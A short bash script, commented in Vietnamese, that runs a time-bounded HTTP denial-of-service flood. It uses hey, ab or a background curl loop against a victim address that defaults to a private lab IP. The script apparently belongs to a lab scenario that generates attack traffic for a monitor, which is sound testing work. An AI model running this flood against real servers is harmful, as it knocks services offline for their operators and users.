#!/bin/bash
# S4 — HTTP DoS gioi han (ATTACKER). KHONG goi la DDoS (1 nguon).
# Mac dinh: 30s, 50 concurrent — dieu chinh theo suc chua victim/monitor.
set -e
VICTIM="${1:-192.168.207.199}"
DURATION="${2:-30}"
CONCUR="${3:-50}"
echo "=== S4 HTTP DoS bounded -> http://$VICTIM/ (${DURATION}s, c=${CONCUR}) ==="
echo "START $(date '+%Y-%m-%d %H:%M:%S %z') epoch=$(date +%s)"
if command -v hey >/dev/null 2>&1; then
  hey -z "${DURATION}s" -c "$CONCUR" "http://$VICTIM/"
elif command -v ab >/dev/null 2>&1; then
  ab -t "$DURATION" -c "$CONCUR" "http://$VICTIM/"
else
  echo "Thieu hey/ab — fallback curl loop"
  END=$((SECONDS + DURATION))
  while [ $SECONDS -lt $END ]; do
    for i in $(seq 1 "$CONCUR"); do curl -s -o /dev/null "http://$VICTIM/" & done
    wait || true
  done
fi
echo "END   $(date '+%Y-%m-%d %H:%M:%S %z') epoch=$(date +%s)"
